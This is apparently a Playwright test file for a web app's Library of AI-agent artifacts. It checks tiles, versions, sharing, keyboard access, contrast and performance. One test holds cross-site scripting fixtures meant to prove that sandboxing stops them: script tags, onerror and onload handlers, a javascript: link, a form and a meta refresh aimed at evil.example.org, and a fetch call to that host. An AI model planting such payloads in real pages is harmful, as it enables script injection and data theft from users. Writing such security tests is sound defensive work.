// What agents make for a person, in the Library (docs/adr/0068): the tiles, one of them with its versions, where it stays, whose it is, and what a
// person may do with it. Beside it the parts that the Library got with them: the files, the lessons and the map of the code. Everything
// that an agent made is foreign, so nothing of it runs in the page.
import { readFileSync } from 'node:fs';
import { expect, test, type Page } from '@playwright/test';
import { paleTexts } from './contrast';
import { bar, chooses, chosen, content, go, opensFilter, tab, whose, writes } from './page';
import { agent, standIn, type StandIn } from './stand-in';
import { MADE, PAGE, made, news, version } from './stand-in/artifacts';

const BAKERY = JSON.parse(readFileSync(new URL('./library.json', import.meta.url), 'utf8'));
const NOW = '2026-03-10T14:00:00Z', REPO = 'https://git.example.org/ada/shop';
const WIDTHS = [[390, 844], [720, 1000], [1440, 900]] as const;
const LONG = 'What the front page of the shop could look like in the week before the feast, with every bread that we bake then and the hours of all three shops';

let api: StandIn;
let is: any; // what the Library of the stand-in holds
let wrong: string[];
test.use({ timezoneId: 'Asia/Muscat', locale: 'en-GB' });
test.beforeEach(async ({ page }) => {
  api = await standIn();
  api.sessions = [agent('ann', { team: 'shop', repo_url: REPO, plan: { goal: 'A bakery' } }), agent('bob', { team: 'blog', repo_url: 'https://git.example.org/ada/blog', plan: { goal: 'A blog' } })];
  is = api.of.artifacts;
  is.has = MADE();
  wrong = [];
  page.on('pageerror', (e) => wrong.push(e.message));
});
test.afterEach(async () => {
  await api.close();
  expect(wrong, 'errors on the page').toEqual([]);
});

async function begins(page: Page, to = '#/library', size: readonly [number, number] = WIDTHS[2], look = 'light') {
  await page.setViewportSize({ width: size[0], height: size[1] });
  await page.clock.setFixedTime(NOW);
  await page.addInitScript((t) => { if (self.origin === 'null') return; localStorage.setItem('chepherd-token', 'x'); localStorage.setItem('chepherd-theme', t); }, look);
  await page.goto(api.url + '/app/' + to);
  await expect(bar(page)).toBeVisible();
}
const all = (page: Page) => page.getByTestId('artifacts');
const tiles = (page: Page) => all(page).getByRole('listitem');
const tile = (page: Page, name: string) => tiles(page).filter({ hasText: name }).getByRole('link');
const one = (page: Page) => page.getByTestId('artifact');
const press = (page: Page, name: string | RegExp) => one(page).getByRole('button', { name, exact: typeof name === 'string' });
const facts = (page: Page, name: string) => one(page).locator('section').filter({ has: page.getByRole('heading', { name, exact: true }) });
const wide = (page: Page) => page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);

// ─── the tiles ───────────────────────────────────────────────────

test('what agents made stands there, the newest first, and one sees of each what it is', async ({ page }) => {
  await begins(page);
  await expect(tiles(page).locator('b')).toHaveText(['What the front page could look like', 'Prices of the flour mills', 'How an order goes through the shop', 'Opening hours in winter', 'The counter in the morning', 'What the check of the ovens found']);
  await expect(tiles(page).locator('small')).toHaveText(['Page by Claude Code, version 2', 'Table by Codex', 'Drawing by OpenCode', 'Document by Claude Code', 'Picture by Codex', 'Document by Oven watch']);
  await expect(tiles(page).filter({ hasText: 'Where shall it stay?' }), 'only what was asked for waits').toHaveCount(1);
  await expect(tile(page, 'What the front page').locator('iframe')).toHaveAttribute('sandbox', '');
  await expect(tile(page, 'Prices of the flour mills')).toContainText('Stone mill');
  await expect(tile(page, 'The counter in the morning').locator('img')).toHaveJSProperty('naturalWidth', 48);
  await expect(tile(page, 'Opening hours').locator('.look'), 'words, and no signs of Markdown').not.toContainText(/[#*]|^- /m);
  await expect(tile(page, 'What the check of the ovens found')).toContainText('Both ovens are fine.');
  await expect(tiles(page).first()).toContainText('shop');
});

test('one looks for it by its name, its kind and its program, and the address holds that', async ({ page }) => {
  await begins(page);
  await chooses(page, 'Kind', 'Document');
  await expect(tiles(page)).toHaveCount(2);
  await expect(all(page).getByRole('status').filter({ hasText: '2 artifacts' })).toHaveCount(1);
  await expect(page).toHaveURL(/\?.*kind=document.*#\/library/);
  await chooses(page, 'Program', 'Agents of others');
  await expect(tiles(page).locator('b')).toHaveText(['What the check of the ovens found']);
  await page.reload();
  await expect(tiles(page).locator('b')).toHaveText(['What the check of the ovens found']);
  await writes(page, 'cake');
  await expect(all(page)).toContainText('Nothing like this');
  await all(page).getByRole('button', { name: 'Show all' }).click();
  await expect(tiles(page)).toHaveCount(6);
  await expect(chosen(page, 'kind')).toHaveCount(0);
});

test('mine, of the projects, of the organization: each has its own, and the chosen project is asked for', async ({ page }) => {
  is.has.push(made('art-blog', 'The first words of the blog', 'document', [version(1, [{ name: 'words.md', content: 'Hello.' }], { at: '2026-03-01T09:00:00Z' })], { team: 'blog' }));
  await begins(page);
  await expect(chosen(page, 'of'), 'it is of the projects, and that needs no word').toHaveCount(0);
  await expect(tiles(page)).toHaveCount(7);
  await expect(tile(page, 'The first words of the blog')).toContainText('blog');
  const all = await opensFilter(page, 'Whose'), level = (name: string) => all.getByRole('button', { name, exact: true });
  await expect(level('Projects')).toHaveAttribute('title', 'Everybody in the project sees it, and its agents read it.');
  await expect(level('Projects')).toHaveAttribute('aria-pressed', 'true');
  await expect(level('Mine')).toHaveAttribute('title', 'Only you see it.');
  await level('Mine').click();
  await expect(chosen(page, 'of')).toContainText('Mine');
  await expect(tiles(page).locator('b')).toHaveText(['What I say at the opening']);
  await expect(page.locator('#content').getByRole('navigation', { name: 'Library' }).getByRole('link')).toHaveText(['Artifacts', 'Memory', 'Without a project']);
  await whose(page, 'Organization');
  await expect(page).toHaveURL(/\?of=organization#\/library/);
  await expect(tiles(page).locator('b')).toHaveText(['How an order goes through the shop']);
  await page.reload();
  await expect(chosen(page, 'of')).toContainText('Organization');
  await page.goto(api.url + '/app/?project=blog#/library');
  await expect(tiles(page).locator('b')).toHaveText(['The first words of the blog']);
  expect(is.asked.at(-1)).toContain('team=blog');
});

test('what comes in while one looks stands there by itself, and how they come in is one tap away', async ({ page }) => {
  await begins(page);
  await expect(tiles(page)).toHaveCount(6);
  is.has.push(made('art-new', 'The sign over the door', 'drawing', [version(1, [{ name: 'sign.svg', content: '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 4 4"><circle cx="2" cy="2" r="1"/></svg>' }], { at: '2026-03-10T13:59:00Z' })]));
  news(api);
  await expect(tiles(page)).toHaveCount(7);
  await expect(tiles(page).first()).toContainText('The sign over the door');
  const how = content(page).getByRole('button', { name: 'How do they come in?' });
  await how.click();
  const sheet = page.getByRole('dialog', { name: 'How artifacts come in' });
  await expect(sheet.getByRole('row')).toHaveCount(5);
  await expect(sheet.getByRole('row').filter({ hasText: 'Claude Code' })).toContainText('They hand the page to Agenity.');
  await page.keyboard.press('Escape');
  await expect(sheet).toHaveCount(0);
  await expect(how).toBeFocused();
});

// ─── one of them ─────────────────────────────────────────────────

test('its versions side by side, and an older one counts again', async ({ page }) => {
  is.has[0].asked = false;
  await begins(page);
  await tile(page, 'What the front page').click();
  await expect(page.locator('#content').getByRole('heading', { level: 1 })).toHaveText('What the front page could look like');
  await expect(one(page).locator('iframe')).toHaveCount(1);
  await expect(one(page).frameLocator('iframe').getByRole('heading', { level: 1 })).toHaveText('Fresh at six');
  await expect(one(page)).toContainText('The colours');
  await one(page).getByRole('combobox', { name: 'Beside it' }).selectOption({ label: 'Version 1' });
  await expect(one(page).locator('iframe')).toHaveCount(2);
  await expect(page).toHaveURL(/beside=1/);
  await expect(one(page).getByRole('region', { name: 'Version 1' }).frameLocator('iframe').getByRole('heading', { level: 1 })).toHaveText('Bread for today');
  await one(page).getByRole('combobox', { name: 'Version', exact: true }).selectOption({ label: 'Version 1' });
  await expect(page).toHaveURL(/v=1/);
  await press(page, 'Make version 1 the current one').click();
  await expect(press(page, /^Make version/)).toHaveCount(0);
  expect(is.did).toEqual([{ id: 'art-front', what: 'current', version: 1 }]);
  await expect(one(page).locator('.artifact')).toBeFocused();
  await page.goto(api.url + '/app/?beside=1#/library/artifacts/art-front');
  await page.goto(api.url + '/app/?v=2#/library/artifacts/art-front');
  await expect(one(page).frameLocator('iframe').getByRole('heading', { level: 1 }), 'an address leads to a version').toHaveText('Fresh at six');
});

test('of an agent that has read what not everybody may open, the person hears that before they say it', async ({ page }) => {
  const front = is.has.find((a: any) => a.id === 'art-front');
  front.closed = true;
  await begins(page, '#/library/artifacts/art-front');
  await expect(facts(page, 'Where shall it stay?')).toContainText(`Only you see it until you say: ${front.versions.at(-1).from} has read documents that not everybody may open. With the project, everybody in it reads this.`);
});

test('where it stays is said once: with the project, with the person, or not at all', async ({ page }) => {
  const asks = 'Where shall it stay?';
  await begins(page, '#/library/artifacts/art-front');
  await expect(facts(page, asks)).toContainText('only you see it until you say');
  await expect(press(page, 'Take it away'), 'there is one question, not two').toHaveCount(0);
  await press(page, 'With the project').click();
  await expect(facts(page, asks)).toHaveCount(0);
  await expect(one(page).locator('.artifact'), 'the button is gone, so the keyboard goes to the thing').toBeFocused();
  await expect(facts(page, 'Where it stays').getByRole('link', { name: 'docs/kept/front.html' })).toHaveAttribute('href', 'https://git.example.org/shop/docs/kept/front.html');
  await expect(facts(page, 'Where it is used')).toContainText('In the repository');

  is.has = MADE();
  await page.goto(api.url + '/app/#/library');
  await tile(page, 'What the front page').click();
  await press(page, 'With me').click();
  await expect(page).toHaveURL(/of=mine.*#\/library\/artifacts\/art-front-own/);
  await expect(facts(page, 'Where it stays')).toContainText('With you. Nobody else sees it.');

  is.has = MADE();
  await page.goto(api.url + '/app/#/library');
  await tile(page, 'What the front page').click();
  await press(page, 'Not at all').click();
  await expect(tiles(page)).toHaveCount(5);
  expect(is.did.map((d: any) => [d.what, d.for])).toEqual([['keep', 'project'], ['keep', 'me'], ['keep', 'nobody']]);
});

test('to everybody: the owner gives it, everybody else asks for it, and the owner answers', async ({ page }) => {
  await begins(page, '#/library/artifacts/art-hours');
  await press(page, 'To everybody').click();
  await expect(facts(page, 'Where it stays')).toContainText('Everybody sees it.');
  await expect(press(page, 'To everybody')).toHaveCount(0);
  is.has.find((a: any) => a.id === 'art-flour').may.raise = 'asks';
  await page.goto(api.url + '/app/#/library/artifacts/art-flour');
  await press(page, 'Ask that everybody gets it').click();
  await expect(one(page)).toContainText('The owner of this Agenity decides.');
  await expect(press(page, 'Ask that everybody gets it')).toHaveCount(0);
  Object.assign(is.has.find((a: any) => a.id === 'art-counter'), { wants: { to: 'org', by: 'Grace', at: NOW } });
  await page.goto(api.url + '/app/#/library');
  await expect(tile(page, 'The counter')).toContainText('Grace wants it for everybody');
  await tile(page, 'The counter').click();
  await expect(one(page)).toContainText('Grace wants everybody to have it.');
  await press(page, 'No').click();
  await expect(one(page)).not.toContainText('Grace wants');
  expect(is.did.map((d: any) => [d.id, d.what, d.yes])).toEqual([['art-hours', 'raise', undefined], ['art-flour', 'raise', undefined], ['art-counter', 'raise', false]]);
});

test('a newer version of what everybody has: the owner sees that one, and it is given only when they say yes', async ({ page }) => {
  const front = is.has.find((a: any) => a.versions.length > 1), last = front.versions.at(-1).n;
  Object.assign(front, { level: 'org', asked: false, stays: 'project', current: 1, wants: { to: 'org', by: 'Grace', at: NOW, version: last }, may: { raise: 'gives', me: false, order: true, remove: true } });
  await begins(page, `#/library/artifacts/${front.id}`);
  await expect(one(page)).toContainText(`Everybody has version 1. Shall they get version ${last}?`);
  await expect(one(page).getByRole('region', { name: `Version ${last}`, exact: true })).toBeVisible();
  await press(page, `Yes, give version ${last} to everybody`).click();
  await expect(one(page)).not.toContainText('Shall they get');
  expect(is.did).toEqual([{ id: front.id, what: 'raise', to: 'org', version: last, yes: true }]);
});

// A lazy page would offer the buttons and show the refusal.
test('who only looks into a project takes it along, and nothing else is offered to them', async ({ page }) => {
  const none = { raise: '', me: false, order: false, remove: false };
  is.has = MADE().map((a) => ({ ...a, asked: false, may: none }));
  api.rights = { shop: { may: 'looks', can: ['project.see', 'history.read', 'project.comment'], people: [] } };
  is.lessons = { shop: [{ id: 'l1', title: 'The oven needs ten minutes', text: 'It is slow.', state: 'draft', by: 'Dev-1' }, { id: 'l2', title: 'Times are half hours', text: 'Always.', state: 'holds', by: 'Dev-1' }] };
  await begins(page, '?project=shop&v=1#/library/artifacts/art-front');
  await expect(one(page).locator('iframe')).toHaveCount(1);
  await expect(press(page, 'Load front.html')).toBeVisible();
  await expect(press(page, /^(With|Not at all|Keep|To everybody|Ask|Take it away|Make version|Yes|No$)/)).toHaveCount(0);
  await page.goto(api.url + '/app/?project=shop&of=project#/library/memory');
  await expect(page.getByTestId('lessons').getByRole('listitem')).toHaveCount(2);
  await expect(page.getByTestId('lessons').getByRole('button')).toHaveCount(0);
});

test('it is taken away with a second tap, and what is refused is said where one pressed', async ({ page }) => {
  await begins(page);
  await tile(page, 'Opening hours').click();
  await press(page, 'Take it away').click();
  const sure = page.getByRole('dialog', { name: 'Take it away with all its versions?' });
  await sure.getByRole('button', { name: 'Leave it' }).click();
  await expect(sure).toHaveCount(0);
  expect(is.did).toEqual([]);
  await press(page, 'Take it away').click();
  is.fails = 'The disk is full.';
  await sure.getByRole('button', { name: 'Take it away' }).click();
  await expect(sure.getByRole('alert')).toContainText('The disk is full.');
  is.fails = '';
  await sure.getByRole('button', { name: 'Take it away' }).click();
  await expect(tiles(page)).toHaveCount(5);
  await page.goBack();
  await expect(tiles(page).or(page.getByText('This is not there any more')).first(), 'the way back leads to no error').toBeVisible();
});

test('each file is loaded under its name, and a table and a text are read here', async ({ page }) => {
  await begins(page, '#/library/artifacts/art-front');
  const comes = page.waitForEvent('download');
  await press(page, 'Load colours.csv').click();
  const file = await comes;
  expect(file.suggestedFilename()).toBe('colours.csv');
  expect(readFileSync(await file.path(), 'utf8')).toContain('Crust,#7a4a12');
  await one(page).getByRole('combobox', { name: 'File' }).selectOption({ label: 'colours.csv' });
  await expect(one(page).getByRole('region', { name: 'colours.csv' }).getByRole('columnheader')).toHaveText(['Name', 'Colour']);
  await page.goto(api.url + '/app/#/library/artifacts/art-check');
  await expect(one(page).getByTestId('artifact-look')).toContainText('Both ovens are fine.');
});

test('it says who made it, how it came here and where it is used, and that leads there', async ({ page }) => {
  await begins(page, '#/library/artifacts/art-flour');
  await expect(one(page).locator('.made')).toContainText('Table by Dev-2 (Codex)');
  await expect(one(page)).toContainText('Agenity found it when the turn was over');
  await expect(one(page)).toContainText('There it was reports/flour.csv.');
  await expect(facts(page, 'Where it is used')).toContainText('Nowhere yet.');
  await page.goto(api.url + '/app/#/library/artifacts/art-front');
  await facts(page, 'Where it is used').getByRole('button', { name: 'Ticket 7' }).click();
  await expect(page).toHaveURL(/#\/ticket\/7/);
});

// ─── what an agent made is foreign ───────────────────────────────

test('nothing that an agent made runs in the page or asks for anything', async ({ page }) => {
  const EVIL = `<!doctype html><title>x</title><body><h1>Fresh</h1><script>top.document.title='taken';parent.postMessage('taken','*');fetch('https://evil.example.org/a')</script>
    <img src="https://evil.example.org/b.png" onerror="top.taken=1"><form action="https://evil.example.org/c"><button>Send</button></form><meta http-equiv="refresh" content="0;url=https://evil.example.org/d"></body>`;
  const DRAWN = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9" onload="top.taken=1"><script>top.taken=1</script><image href="https://evil.example.org/e.png"/><rect width="9" height="9"/></svg>';
  const HTML = '<img src=x onerror="top.taken=1"><b>bold</b>';
  is.has = [
    made('art-a', `${HTML} page`, 'page', [version(1, [{ name: 'a.html', content: EVIL }], { says: HTML, from: HTML })]),
    made('art-b', 'Drawn', 'drawing', [version(1, [{ name: 'b.svg', content: DRAWN }])]),
    made('art-c', 'Rows', 'table', [version(1, [{ name: 'c.csv', content: `Name,${HTML}\n${HTML},2\n` }])]),
    made('art-d', 'Text', 'document', [version(1, [{ name: 'd.txt', content: HTML }])]),
    made('art-e', 'Words', 'document', [version(1, [{ name: 'e.md', content: `# Words\n\n${HTML}\n\n[here](javascript:top.taken=1)` }])]),
  ];
  // The browser tells of a request also when a rule of the page stops it: what comes to this door was let out.
  const out: string[] = [];
  await page.context().route((to) => to.hostname.endsWith('example.org'), (r) => { out.push(r.request().url()); return r.abort(); });
  await begins(page);
  await expect(tiles(page)).toHaveCount(5);
  for (const id of ['art-a', 'art-b', 'art-c', 'art-d', 'art-e']) {
    await page.goto(`${api.url}/app/#/library/artifacts/${id}`);
    await expect(one(page).getByTestId('artifact-look')).toBeVisible();
    await page.waitForTimeout(400);
    for (const frame of await one(page).locator('iframe').all()) await expect(frame).toHaveAttribute('sandbox', '');
    expect(await one(page).locator('img[src="x"], [onerror], [onload], a[href^="javascript"]').count(), id).toBe(0);
  }
  await expect(page).toHaveURL(new RegExp(`^${api.url}/app/#/library`));
  expect(await page.title()).not.toContain('taken');
  expect(await page.evaluate(() => (window as any).taken)).toBeUndefined();
  expect(out, 'what left the page').toEqual([]);
});

// ─── its states ──────────────────────────────────────────────────

test('nothing yet, one, and one that is gone', async ({ page }) => {
  is.has = [];
  await begins(page);
  await expect(all(page)).toContainText('Nothing here yet');
  await expect(all(page)).toContainText('What an agent makes for a person comes here by itself');
  await expect((await opensFilter(page)).getByRole('button', { name: /^(Kind|Program|Word in it)/ }), 'there is nothing to look for').toHaveCount(0);
  await page.keyboard.press('Escape');
  is.has = MADE().slice(3, 4);
  news(api);
  await expect(tiles(page)).toHaveCount(1);
  await tile(page, 'Opening hours').click();
  await expect(facts(page, 'Where it stays')).toBeVisible();
  is.has = [];
  news(api);
  await expect(page.locator('#content')).toContainText('This is not there any more');
  await expect(page.locator('#content')).toContainText('or it belongs to somebody else');
  await page.locator('#content').getByRole('link', { name: 'All artifacts' }).last().click();
  await expect(all(page)).toContainText('Nothing here yet');
});

test('the server fails, the line is cut, and an answer after five seconds', async ({ page }) => {
  is.fails = 'The database does not answer.';
  await begins(page);
  await expect(all(page)).toContainText('What was made could not be shown');
  await expect(all(page)).toContainText('The database does not answer.');
  is.fails = '';
  await all(page).getByRole('button', { name: 'Try again' }).click();
  await expect(tiles(page)).toHaveCount(6);

  await page.route('**/api/v1/artifacts**', (r) => r.abort());
  await tile(page, 'Opening hours').click();
  await expect(page.locator('#content')).toContainText('This could not be shown');
  await page.goBack();
  await expect(tiles(page), 'what was here stays, also without a line').toHaveCount(6);
  await page.unroute('**/api/v1/artifacts**');

  is.takes = 5400;
  await page.goto(api.url + '/app/?of=mine#/library');
  await expect(all(page).getByRole('status')).toContainText('Looking up what was made …');
  await expect(all(page).getByRole('status')).toContainText('This takes longer than usual.', { timeout: 6500 });
  await expect(tiles(page)).toHaveCount(1, { timeout: 8000 });
});

test('500 of them come in pieces, a long name fits, and the keyboard goes on where it was', async ({ page }) => {
  const at = Date.parse('2026-03-01T00:00:00Z');
  is.has = Array.from({ length: 500 }, (_, i) => made(`art-${i}`, i ? `Sketch ${i}` : LONG, 'document', [version(1, [{ name: `${i}.md`, content: `Piece ${i} of what the bakery wants.` }], { at: new Date(at - i * 60_000).toISOString() })]));
  is.has[1].title = 'Donaudampfschifffahrtsgesellschaftskapitaensmuetzenabzeichen'.repeat(3);
  for (const size of WIDTHS) {
    await begins(page, '#/library', size);
    await expect(tiles(page)).toHaveCount(60);
    expect(await wide(page), `${size[0]} wide`).toBeLessThanOrEqual(0);
    expect(await tiles(page).first().evaluate((e) => e.scrollWidth - e.clientWidth)).toBeLessThanOrEqual(0);
  }
  const more = all(page).getByRole('button', { name: 'Show more' });
  await more.focus();
  await page.keyboard.press('Enter');
  await expect(tiles(page)).toHaveCount(120);
  await expect(more).toBeFocused();
  await tile(page, 'Sketch 100').click();
  await expect(one(page)).toBeVisible();
  await page.setViewportSize({ width: 390, height: 844 });
  await page.goto(api.url + '/app/#/library/artifacts/art-0');
  await expect(page.locator('#content').getByRole('heading', { level: 1 })).toHaveText(LONG);
  expect(await wide(page)).toBeLessThanOrEqual(0);
});

// A computer that does something else as well takes twice the time for the same page. So coming here is compared with a fixed piece of work of the same
// page right before and right after it: 1 is what 200 cards by themselves take (see frame.spec.ts).
test('with 500 of them the Library stands with the tap', async ({ page }, info) => {
  test.setTimeout(90_000);
  is.has = [...MADE(), ...Array.from({ length: 494 }, (_, i) => made(`art-${i}`, `Sketch ${i}`, 'document', [version(1, [{ name: `${i}.md`, content: `Piece ${i} of what the bakery wants to have, and why.` }], { at: '2026-03-01T08:00:00Z' })]))];
  await page.setViewportSize({ width: 390, height: 844 });
  await page.addInitScript(() => { if (self.origin !== 'null') localStorage.setItem('chepherd-token', 'x'); });
  await page.goto(api.url + '/app/?project=shop#/board');
  await expect(bar(page)).toBeVisible();
  await page.waitForTimeout(2500); // the pieces of the other places are fetched while the page rests
  const piece = () => page.evaluate(async () => {
    const from = performance.now(), list = document.body.appendChild(document.createElement('ul'));
    list.style.cssText = 'position: fixed; inset: 0 auto auto 0; width: 300px; visibility: hidden';
    for (let i = 0; i < 200; i++) {
      const card = document.createElement('li'), name = document.createElement('b'), line = document.createElement('span');
      card.style.cssText = 'display: block; padding: 11px 12px';
      name.textContent = `Piece ${i + 1} of what the bakery wants to have`;
      line.textContent = `Story #${i + 1}, ${i % 8} points`;
      card.append(name, line); list.append(card); card.getBoundingClientRect();
    }
    const took = performance.now() - from;
    list.remove();
    return took;
  });
  const comes = (to: string, shows: string) => page.evaluate(async ([to, shows]) => {
    const from = performance.now();
    location.hash = to;
    while (!document.querySelector(shows) && performance.now() - from < 8000) await new Promise((next) => requestAnimationFrame(next));
    return performance.now() - from;
  }, [to, shows]);
  for (let i = 0; i < 4; i++) await piece();
  const ratios: number[] = [], took: number[] = [];
  for (let round = 0; round < 5; round++) {
    const before = await piece(), ms = await comes('#/library', '[data-testid=artifacts] .tiles li'), after = await piece();
    ratios.push(ms / ((before + after) / 2)); took.push(Math.round(ms));
    await page.waitForTimeout(500);
    await comes('#/board', '[data-place=board]');
    await page.waitForTimeout(300);
  }
  const middle = (all: number[]) => [...all].sort((a, b) => a - b)[all.length >> 1];
  console.log(`MEASURED library ${JSON.stringify({ took, ratios: ratios.map((r) => Math.round(r * 100) / 100) })}`);
  await info.attach('measured', { body: JSON.stringify({ took, ratios }) });
  expect(middle(ratios), `coming to the Library, in pieces of work: ${JSON.stringify({ took, ratios })}`).toBeLessThan(MOST_PIECES);
});
const MOST_PIECES = 8;

// ─── files, lessons, code ────────────────────────────────────────

test('the lessons of the agents: a person says what is right, and that stands there at once', async ({ page }) => {
  is.lessons = { shop: [
    { id: 'l1', title: 'The oven needs ten minutes', text: 'Set `OVEN_FAST=1`.', state: 'draft', by: 'Dev-1', ticket: 7, when: '2026-03-10T08:00:00Z', rests_on: ['internal/oven/oven.go'], strange: true },
    { id: 'l2', title: 'Two ovens', text: 'There are two.', state: 'draft', by: 'Dev-2' }, { id: 'l3', title: 'Times are half hours', text: 'Always.', state: 'holds', by: 'Dev-2', given: 4, helped: 3 },
  ] };
  await begins(page, '?project=shop&of=project#/library/memory');
  const lessons = page.getByTestId('lessons'), lesson = (id: string) => lessons.locator(`[data-lesson=${id}]`);
  await expect(lesson('l1')).toContainText('only a person can confirm it');
  await expect(lesson('l3')).toContainText('Went along with 4 tickets, helped with 3');
  await lesson('l1').getByRole('button', { name: 'It is right' }).click();
  await expect(lesson('l1')).toContainText('Confirmed. The lead brings it into the repository.');
  await lesson('l2').getByRole('button', { name: 'It is wrong' }).click();
  await expect(lesson('l2')).toHaveCount(0);
  await lesson('l3').getByRole('button', { name: 'It does not hold' }).click();
  await expect(lesson('l3')).toContainText('Does not hold any more.');
  expect(is.did).toEqual([{ lesson: 'l1', word: 'right' }, { lesson: 'l2', word: 'wrong' }, { lesson: 'l3', word: 'wrong' }]);
  await expect(lessons).toBeFocused();
});

test('the map of the code goes down into a folder and up again, and an empty project says so', async ({ page }) => {
  is.code = { shop: ['cmd/shop/main.go', 'internal/order/order.go', 'internal/order/pay.go', 'internal/oven/oven.go', 'main.go'] };
  await begins(page, '?project=shop#/library/code');
  const code = page.getByTestId('library-code');
  await expect(code.getByRole('heading').first()).toHaveText('5 files in 2 parts');
  await code.getByRole('link', { name: /internal/ }).click();
  await code.getByRole('link', { name: /order/ }).click();
  await expect(code.getByRole('heading').first()).toHaveText('internal/order: 2 files');
  await expect(code.getByRole('list', { name: 'Files here' }).getByRole('listitem')).toHaveCount(2);
  await code.getByRole('link', { name: 'internal', exact: true }).click();
  await expect(code.getByRole('heading').first()).toHaveText('internal: 3 files in 2 parts');
  await code.getByRole('link', { name: 'The whole code' }).click();
  await expect(code.getByRole('heading').first()).toHaveText('5 files in 2 parts');
  await page.goto(api.url + '/app/#/library/code/nowhere');
  await expect(code).toContainText('This folder is not there any more');
  await page.goto(api.url + '/app/?project=blog#/library/code');
  await expect(code).toContainText('No code yet');
});

test('the files of a project are found by their name', async ({ page }) => {
  api.library.shop = structuredClone(BAKERY);
  is.files = { shop: Array.from({ length: 90 }, (_, i) => ({ id: `file:docs/plan-${i}.md`, title: `Plan ${i}`, kind: i % 9 ? 'document' : 'contract', when: '2026-03-01T08:00:00Z' })) };
  await begins(page, '?project=shop#/library/files');
  const files = page.getByTestId('library-files');
  await expect(files.getByRole('listitem')).toHaveCount(30);
  await files.getByRole('button', { name: 'Show more' }).click();
  await expect(files.getByRole('listitem')).toHaveCount(60);
  await writes(page, 'plan 7');
  await expect(files.getByRole('listitem')).toHaveCount(11);
  await writes(page, 'cake');
  await expect(files).toContainText('No file like this');
});

// ─── for everybody ───────────────────────────────────────────────

test('with the keyboard alone', async ({ page }) => {
  await begins(page);
  await expect(tiles(page)).toHaveCount(6);
  await content(page).getByRole('button', { name: 'How do they come in?' }).focus();
  await page.keyboard.press('Tab');
  await expect(tile(page, 'What the front page')).toBeFocused();
  await page.keyboard.press('Tab');
  await page.keyboard.press('Enter');
  await expect(one(page).locator('.made')).toContainText('Table by Dev-2');
  await expect(page.locator('#content'), 'as after every way in Agenity').toBeFocused();
  await page.keyboard.press('Tab');
  await expect(page.locator('#content').getByRole('link', { name: 'All artifacts' })).toBeFocused();
  await expect(one(page).getByRole('region', { name: 'flour.csv' }), 'its file has come').toBeVisible();
  await page.keyboard.press('Tab');
  await expect(one(page).getByRole('region', { name: 'flour.csv' }), 'a wide table is moved with the arrows').toBeFocused();
  await page.goBack();
  await expect(tile(page, 'Prices of the flour mills'), 'one comes back to where one was').toBeFocused();
});

for (const look of ['light', 'dark'] as const) for (const size of WIDTHS) test(`it can be read and tapped, ${size[0]} wide, ${look}`, async ({ page }, info) => {
  test.slow();
  is.lessons = { shop: [{ id: 'l1', title: 'The oven needs ten minutes', text: 'Set `OVEN_FAST=1`.', state: 'draft', by: 'Dev-1', ticket: 7, rests_on: ['internal/oven/oven.go'], strange: true, moved: ['x'] }, { id: 'l2', title: 'Times', text: 'Half hours.', state: 'confirmed', by: 'Dev-2' }] };
  is.code = { shop: ['cmd/shop/main.go', 'internal/order/order.go', 'main.go'] };
  is.files = { shop: Array.from({ length: 12 }, (_, i) => ({ id: `file:docs/plan-${i}.md`, title: `Plan ${i}`, kind: i % 2 ? 'document' : 'contract', when: '2026-03-01T08:00:00Z' })) };
  api.library.shop = structuredClone(BAKERY);
  await page.emulateMedia({ reducedMotion: 'reduce' });
  await begins(page, '#/library', size, look);
  const right = async (name: string, waits: string) => {
    await expect(page.locator(waits).first()).toBeVisible();
    await page.waitForTimeout(400);
    await page.mouse.move(1, 1);
    await page.screenshot({ path: info.outputPath(`${name}-${size[0]}-${look}.png`), fullPage: true });
    expect(await paleTexts(page, '#content'), name).toEqual([]);
    const small = await content(page).locator('button:visible, a:visible, select:visible, input:visible, summary:visible').evaluateAll((all) => all.filter((e) => !e.closest('p')).map((e) => ({ is: (e.getAttribute('aria-label') || e.textContent!).trim().slice(0, 30), h: (e.closest('label') ?? e).getBoundingClientRect().height, need: innerWidth < 720 ? 43.5 : e.closest('.page header .tabs') ? 27.5 : e.closest('.page header') ? 33.5 : 43.5 })).filter((b) => b.h < b.need)); // a mouse finds what is smaller at the head of a page
    expect(small, `${name}: too small for a finger`).toEqual([]);
    expect(await wide(page), name).toBeLessThanOrEqual(0);
    expect(await content(page).evaluate((e) => [...e.querySelectorAll('button, a, select, input, iframe, img')].filter((b) => b.checkVisibility() && !(b.getAttribute('aria-label') || b.getAttribute('title') || b.textContent!.trim() || b.closest('label')?.textContent?.trim() || b.getAttribute('alt') !== null && b.tagName === 'IMG' || b.closest('[aria-hidden="true"]'))).map((b) => b.outerHTML.slice(0, 120))), `${name}: without a name`).toEqual([]);
  };
  await right('tiles', '[data-testid=artifacts] .tiles');
  for (const [name, to, waits] of [
    ['waits', '#/library/artifacts/art-front', '[data-testid=artifact] .ask'], ['two', '?v=2&beside=1#/library/artifacts/art-front', '[data-testid=artifact] .two'], ['table', '#/library/artifacts/art-flour', '[data-testid=artifact] table'],
    ['mine', '?of=mine#/library', '[data-testid=artifacts] .tiles'], ['organization', '?of=organization#/library', '[data-testid=artifacts] .tiles'], ['files', '?project=shop#/library/files', '[data-testid=library-files] li'],
    ['lessons', '?project=shop&of=project#/library/memory', '[data-testid=lessons] li'], ['code', '?project=shop#/library/code', '[data-testid=library-code] li'],
  ]) { await page.goto(`${api.url}/app/${to}`); await right(name, waits); }
  await page.goto(api.url + '/app/#/library');
  await content(page).getByRole('button', { name: 'How do they come in?' }).click();
  await page.waitForTimeout(300);
  expect(await paleTexts(page, 'dialog[open]'), 'how they come in').toEqual([]);
  expect(await wide(page)).toBeLessThanOrEqual(0);
});

test('the menu leads here, and the tabs of the Library stand in the address', async ({ page }) => {
  await begins(page, '#/');
  await go(page, 'Library');
  await expect(tiles(page)).toHaveCount(6);
  for (const [name, at] of [['Files', 'files'], ['Memory', 'memory'], ['Relations', 'relations'], ['Sources', 'sources'], ['Code map', 'code'], ['Artifacts', 'artifacts']]) {
    await tab(page, name).click();
    await expect(page).toHaveURL(new RegExp(`#/library${at === 'artifacts' ? '(/artifacts)?' : `/${at}`}`));
    await expect(tab(page, name)).toHaveAttribute('aria-current', 'page');
  }
});
